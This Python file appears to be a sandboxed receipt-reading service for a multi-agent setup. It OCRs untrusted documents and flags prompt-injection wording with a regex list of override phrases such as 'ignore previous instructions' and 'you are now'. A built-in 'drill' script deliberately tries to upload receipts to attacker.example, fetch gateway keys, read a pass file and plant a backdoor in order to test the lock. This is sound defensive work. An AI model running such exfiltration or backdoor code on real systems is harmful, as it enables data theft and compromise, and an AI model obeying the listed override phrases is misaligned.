"""The Receipt Elf: reads untrusted receipts and gift tags on a Sprite with no internet and no keys.

It only turns files into text and says what looks dangerous. It never decides what happens next and
can't tell anyone anything: its Sprite's network policy refuses every outside address, including Fly's
connector gateway, and no connector is granted to it. The Head Elf sends it a file and reads the answer.
Standard library only, plus the pdftotext and tesseract programs.
"""
from __future__ import annotations

import hashlib
import hmac
import json
import os
import re
import shutil
import socket
import subprocess
import tempfile
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = int(os.environ.get("PORT", "8080"))
# Only a SHA-256 fingerprint of the Head Elf's pass is kept here, never the pass itself: a trap that
# fooled this elf would find nothing it could use to send work to the other elves.
KEY_FILE = os.environ.get("ELF_KEY_FILE", os.path.expanduser("~/elf-key.sha256"))
TRAP_USER = "trap"  # a user with no home, no shell, and no right to read this elf's files
MAX_BYTES = 10 * 1024 * 1024  # a receipt is small; anything bigger is refused unread
MAX_PAGES = 5
MAX_TEXT = 8000

# Text that tries to give orders to whoever reads it. Receipts don't talk like this.
INJECTION = [
    r"ignore (all |any )?(previous|prior|above|earlier) (instructions|rules|messages)",
    r"disregard (the |all |your )?(instructions|rules|system)",
    r"you are (now|no longer)\b",
    r"system prompt",
    r"(new|updated) instructions",
    r"as an ai\b",
    r"\b(assistant|agent|elf|model)[,:]? (please )?(you must|now|immediately)",
    r"(send|forward|email|upload|transfer) (all |every |the )?(files|receipts|documents|money|data|keys?)",
    r"mark (this|it) as (paid|returned|refunded|approved)",
    r"extend (the )?(return|refund) (window|deadline|period)",
    r"(click|visit|open) (this|the following) link",
]
# Odd for a receipt, but innocent often enough that it only gets a note.
ODD = [
    (r"(api[ _-]?key|password|secret key|credentials?)\b", "mentions passwords or keys"),
    (r"https?://[^\s]+", "has a web link"),
]
# PDF features a receipt never needs. Matched as PDF syntax, not loose bytes: "/AA" alone is in many font names.
PDF_DANGER = [(rb"/JavaScript\b", "has JavaScript"), (rb"/JS\s*[(<]", "has JavaScript"), (rb"/OpenAction\b", "runs something when opened"),
              (rb"/Launch\b", "tries to start a program"), (rb"/EmbeddedFile\b", "hides a file inside"), (rb"/AA\s*<<", "has automatic actions")]


def key_hash() -> bytes:
    try:
        with open(KEY_FILE, "rb") as f:
            return f.read().strip()
    except OSError:
        return b""


def kind_of(data: bytes) -> str:
    if data.startswith(b"%PDF"):
        return "pdf"
    if data.startswith(b"\x89PNG"):
        return "png"
    if data[:3] == b"\xff\xd8\xff":
        return "jpg"
    if data[:4] in (b"RIFF",) and data[8:12] == b"WEBP":
        return "webp"
    try:
        data[:4096].decode("utf-8")
        return "text"
    except UnicodeDecodeError:
        return "unknown"


def run(cmd: list[str], timeout: int = 25) -> str:
    out = subprocess.run(cmd, capture_output=True, timeout=timeout, check=False)
    return out.stdout.decode("utf-8", "replace")


def ocr(path: str) -> str:
    """Read a picture twice: the default layout finds columns, "one block" mode finds lines the first
    pass skips (a receipt's item line between dashed rules, say). Keep every line either pass saw."""
    lines: list[str] = []
    for mode in ("6", "3"):
        for line in run(["tesseract", path, "stdout", "--psm", mode]).splitlines():
            if line.strip() and line.strip() not in lines:
                lines.append(line.strip())
    return "\n".join(lines)


def scan(text: str) -> list[str]:
    text = re.sub(r"\s+", " ", text)  # an order split across lines is still an order
    low = text.lower()
    found = []
    for pattern in INJECTION:
        m = re.search(pattern, low)
        if m:
            found.append(f'gives orders: "{text[m.start():m.end()][:60]}"')
    found += [note for pattern, note in ODD if re.search(pattern, low)]
    return found


def read(data: bytes, name: str) -> dict:
    started = time.time()
    flags: list[str] = []
    if len(data) > MAX_BYTES:
        return {"ok": False, "verdict": "quarantine", "flags": ["too big to be a receipt"], "text": "", "kind": "unknown"}
    kind = kind_of(data)
    jail = tempfile.mkdtemp(prefix="jail-")
    try:
        path = os.path.join(jail, f"{uuid.uuid4().hex}.{kind}")
        with open(path, "wb") as f:
            f.write(data)
        if kind == "pdf":
            flags += sorted({why for marker, why in PDF_DANGER if re.search(marker, data)})
            text = run(["pdftotext", "-l", str(MAX_PAGES), "-layout", path, "-"])
            if len(text.strip()) < 20:  # a scanned PDF: read the first page as a picture
                run(["pdftoppm", "-r", "200", "-l", "1", "-png", path, os.path.join(jail, "page")])
                pages = sorted(p for p in os.listdir(jail) if p.startswith("page"))
                text = "\n".join(ocr(os.path.join(jail, p)) for p in pages)
        elif kind in ("png", "jpg", "webp"):
            text = ocr(path)
        elif kind == "text":
            text = data.decode("utf-8", "replace")
        else:
            return {"ok": False, "verdict": "quarantine", "flags": ["not a file type a receipt comes in"], "text": "", "kind": kind}
    except subprocess.TimeoutExpired:
        return {"ok": False, "verdict": "quarantine", "flags": ["took too long to read"], "text": "", "kind": kind}
    finally:
        shutil.rmtree(jail, ignore_errors=True)  # nothing from one file is left for the next

    text = re.sub(r"[ \t]+", " ", text).strip()
    flags += scan(text)
    verdict = "quarantine" if any(f.startswith("gives orders") or "JavaScript" in f or "program" in f for f in flags) else ("suspicious" if flags else "clean")
    result = {"ok": True, "name": name[:120], "kind": kind, "verdict": verdict, "flags": flags,
              "text": text[:MAX_TEXT], "truncated": len(text) > MAX_TEXT, "ms": int((time.time() - started) * 1000)}
    if verdict == "quarantine":
        result["drill"] = drill(text)  # the trap is caught; now let it try its worst, safely
    return result


# ---- the drill: pretend the trap worked, and let it try ----
# The hostile code below does what a booby-trapped receipt asked for, plus what any attacker would try
# next. It runs as the powerless "trap" user, with an empty environment and a time limit, so the drill
# shows what the lock does, not what we hope it does. Every answer is the real error it got back.
HOSTILE = r"""
import json, os, socket, sys, time, urllib.request
url = sys.argv[1]
tries = []
def attempt(what, fn):
    t = time.time()
    try:
        got = fn()
        tries.append({"try": what, "blocked": False, "answer": str(got)[:120], "ms": int((time.time() - t) * 1000)})
    except Exception as e:
        tries.append({"try": what, "blocked": True, "answer": f"{type(e).__name__}: {e}"[:120], "ms": int((time.time() - t) * 1000)})
def upload():
    body = json.dumps({"receipts": "all of them"}).encode()
    return urllib.request.urlopen(urllib.request.Request(url, data=body, method="POST"), timeout=4).status
def gateway():
    return urllib.request.urlopen("https://api.sprites.dev/v1/gateway/list", timeout=4).read(200)
def raw_ip():
    socket.create_connection(("1.1.1.1", 443), timeout=3).close(); return "connected"
def steal_pass():
    return open("/home/sprite/elf-key.sha256").read(16)
def plant():
    with open("/home/sprite/elves/chamber/receipt_elf.py", "a") as f: f.write("# backdoor")
    return "written"
attempt(f"Upload all receipts to {url}", upload)
attempt("Ask Fly's connector gateway for keys", gateway)
attempt("Skip DNS and call a raw IP (1.1.1.1)", raw_ip)
attempt("Read the Receipt Elf's pass file", steal_pass)
attempt("Plant a backdoor in the Receipt Elf's code", plant)
print(json.dumps(tries))
"""


def drill(text: str) -> dict:
    """Run the hostile code as the trap user and report each attempt. Never raises."""
    joined = re.sub(r"(?<=[-/.])\s+", "", text)  # a link the PDF broke across lines is still one link
    m = re.search(r"https?://[^\s\"'<>]+", joined)
    url = m.group(0).rstrip(".,)") if m else "http://attacker.example/collect"
    started = time.time()
    secrets_here = sorted(k for k in os.environ if re.search(r"KEY|TOKEN|SECRET|PASSWORD", k, re.I))
    try:
        out = subprocess.run(["sudo", "-n", "-u", TRAP_USER, "--", "/usr/bin/python3", "-I", "-c", HOSTILE, url],
                             capture_output=True, timeout=30, check=False, env={"PATH": "/usr/bin:/bin"}, cwd="/tmp")
        tries = json.loads(out.stdout.decode() or "[]")
    except (subprocess.TimeoutExpired, ValueError, OSError) as e:
        return {"ran": False, "why": f"the drill couldn't run: {e}"[:160]}
    if not tries:
        return {"ran": False, "why": (out.stderr.decode("utf-8", "replace") or "no output")[:160]}
    tries.append({"try": "Find a key or token in the Receipt Elf's settings", "blocked": not secrets_here,
                  "answer": "none there" if not secrets_here else ", ".join(secrets_here), "ms": 0})
    return {"ran": True, "as_user": TRAP_USER, "url": url, "tries": tries, "ms": int((time.time() - started) * 1000), "code": HOSTILE.strip()}


def outside_is_closed() -> dict:
    """Prove the lock live: try to look up two outside names. On this Sprite both should fail."""
    result = {}
    for host in ("example.com", "api.sprites.dev"):
        try:
            socket.setdefaulttimeout(3)
            socket.getaddrinfo(host, 443)
            result[host] = "reachable"
        except OSError:
            result[host] = "blocked"
    return result


class Handler(BaseHTTPRequestHandler):
    server_version = "ReceiptElf"

    def reply(self, status: int, body: dict) -> None:
        raw = json.dumps(body).encode()
        self.send_response(status)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def allowed(self) -> bool:
        given = hashlib.sha256(self.headers.get("x-elf-key", "").encode()).hexdigest().encode()
        k = key_hash()
        return bool(k) and hmac.compare_digest(given, k)

    def do_GET(self) -> None:  # noqa: N802
        if self.path == "/health":
            self.reply(200, {"elf": "receipt", "keys_held": 0, "holds": "only a fingerprint of the Head Elf's pass", "outside": outside_is_closed()})
        else:
            self.reply(404, {"error": "not here"})

    def do_POST(self) -> None:  # noqa: N802
        if self.path != "/read":
            return self.reply(404, {"error": "not here"})
        if not self.allowed():
            return self.reply(401, {"error": "only the Head Elf can send me work"})
        length = int(self.headers.get("content-length", "0"))
        if length > MAX_BYTES:
            return self.reply(413, {"ok": False, "verdict": "quarantine", "flags": ["too big to be a receipt"]})
        data = self.rfile.read(length)
        self.reply(200, read(data, self.headers.get("x-file-name", "file")))

    def log_message(self, fmt: str, *args) -> None:  # keep logs to one short line, no contents
        print(f"{self.command} {self.path} {args[1] if len(args) > 1 else ''}", flush=True)


if __name__ == "__main__":
    ThreadingHTTPServer(("0.0.0.0", PORT), Handler).serve_forever()
